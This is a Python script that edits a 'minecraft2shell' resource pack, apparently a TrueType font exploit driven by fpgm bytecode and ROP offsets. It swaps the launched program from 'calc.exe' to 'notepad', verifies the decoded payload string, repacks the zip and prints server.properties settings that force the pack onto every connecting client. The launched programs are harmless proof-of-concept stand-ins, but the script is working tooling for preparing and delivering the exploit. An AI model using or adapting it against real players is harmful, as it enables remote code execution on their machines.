#!/usr/bin/env python3
"""
patch_notepad.py — replace the payload string "calc.exe" with "notepad"
in every TrueType face of a minecraft2shell resource pack.

Both strings are 8 bytes, so storage layout, ROP offsets and file lengths
stay byte-for-byte identical. Only four PUSHW constants change per face.

Usage:
    python patch_notepad.py <resource-pack.zip> [-o out.zip]
"""
import argparse
import os
import shutil
import struct
import sys
import tempfile
import zipfile

from fontTools.ttLib import TTFont

# storage index -> (original_a, new_a, original_b, new_b)
# value written = (a << 16) | b, read back as little-endian ASCII
PAIRS = {
    "14552": ("25452", "25972", "24931", "28526"),  # "cl","ac" -> "te","on"
    "14553": ("25976", "100", "25902", "24944"),    # "xe","e." -> "d\\0","pa"
}


def patch_face(path):
    """Patch one TTF in place. Returns number of edits applied."""
    font = TTFont(path)
    asm = list(font["fpgm"].program.getAssembly())
    hits = 0

    for i, line in enumerate(asm):
        key = line.strip()
        if key not in PAIRS:
            continue
        old_a, new_a, old_b, new_b = PAIRS[key]
        # layout: [index][PUSHW][a] ... [PUSHW][b][ADD][WS]
        if i + 10 >= len(asm):
            continue
        if asm[i + 2].strip() == old_a and asm[i + 10].strip() == old_b:
            asm[i + 2] = asm[i + 2].replace(old_a, new_a)
            asm[i + 10] = asm[i + 10].replace(old_b, new_b)
            hits += 1
        elif asm[i + 2].strip() == new_a and asm[i + 10].strip() == new_b:
            hits += 1  # already patched

    if hits:
        font["fpgm"].program.fromAssembly(asm)
        font.save(path, reorderTables=False)
    return hits


def decode_payload(path):
    """Read the two storage cells back as a string, for verification."""
    font = TTFont(path)
    asm = font["fpgm"].program.getAssembly()
    cells = {}
    for i, line in enumerate(asm):
        key = line.strip()
        if key in ("14552", "14553"):
            cells[key] = (int(asm[i + 2]), int(asm[i + 10]))

    if len(cells) != 2:
        return None

    out = b""
    for key in ("14552", "14553"):
        a, b = cells[key]
        value = ((a & 0xFFFF) << 16) | (b & 0xFFFF)
        out += struct.pack("<I", value)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("pack", help="input resource-pack.zip")
    ap.add_argument("-o", "--out", help="output zip path")
    ap.add_argument("--keep", help="keep the unpacked tree here for inspection")
    args = ap.parse_args()

    out_zip = args.out or args.pack.replace(".zip", "-notepad.zip")
    work = args.keep or tempfile.mkdtemp(prefix="m2s-")

    with zipfile.ZipFile(args.pack) as zf:
        zf.extractall(work)

    faces = []
    for root, _dirs, files in os.walk(work):
        for name in files:
            if name.endswith(".ttf"):
                faces.append(os.path.join(root, name))
    faces.sort()

    if not faces:
        sys.exit("no .ttf found in archive")

    ok = 0
    for fp in faces:
        if patch_face(fp) == 2:
            ok += 1
        else:
            print("  unexpected layout:", fp)

    sample = decode_payload(faces[0])
    mismatch = sum(1 for fp in faces if decode_payload(fp) != sample)

    print(f"faces patched : {ok}/{len(faces)}")
    print(f"decoded string: {sample!r}")
    print(f"decode mismatch across faces: {mismatch}")

    # repack with the same flat 289-entry layout the original uses
    if os.path.exists(out_zip):
        os.remove(out_zip)
    with zipfile.ZipFile(out_zip, "w", zipfile.ZIP_DEFLATED) as zf:
        for root, _dirs, files in os.walk(work):
            for name in sorted(files):
                full = os.path.join(root, name)
                arc = os.path.relpath(full, work)
                zf.write(full, arc)

    import hashlib

    sha1 = hashlib.sha1(open(out_zip, "rb").read()).hexdigest()
    print(f"output        : {out_zip}")
    print(f"sha1          : {sha1}")
    print()
    print("server.properties:")
    print(f"  resource-pack=file:///{os.path.abspath(out_zip).replace(os.sep, '/')}")
    print(f"  resource-pack-sha1={sha1}")
    print("  require-resource-pack=true")

    if not args.keep:
        shutil.rmtree(work, ignore_errors=True)


if __name__ == "__main__":
    main()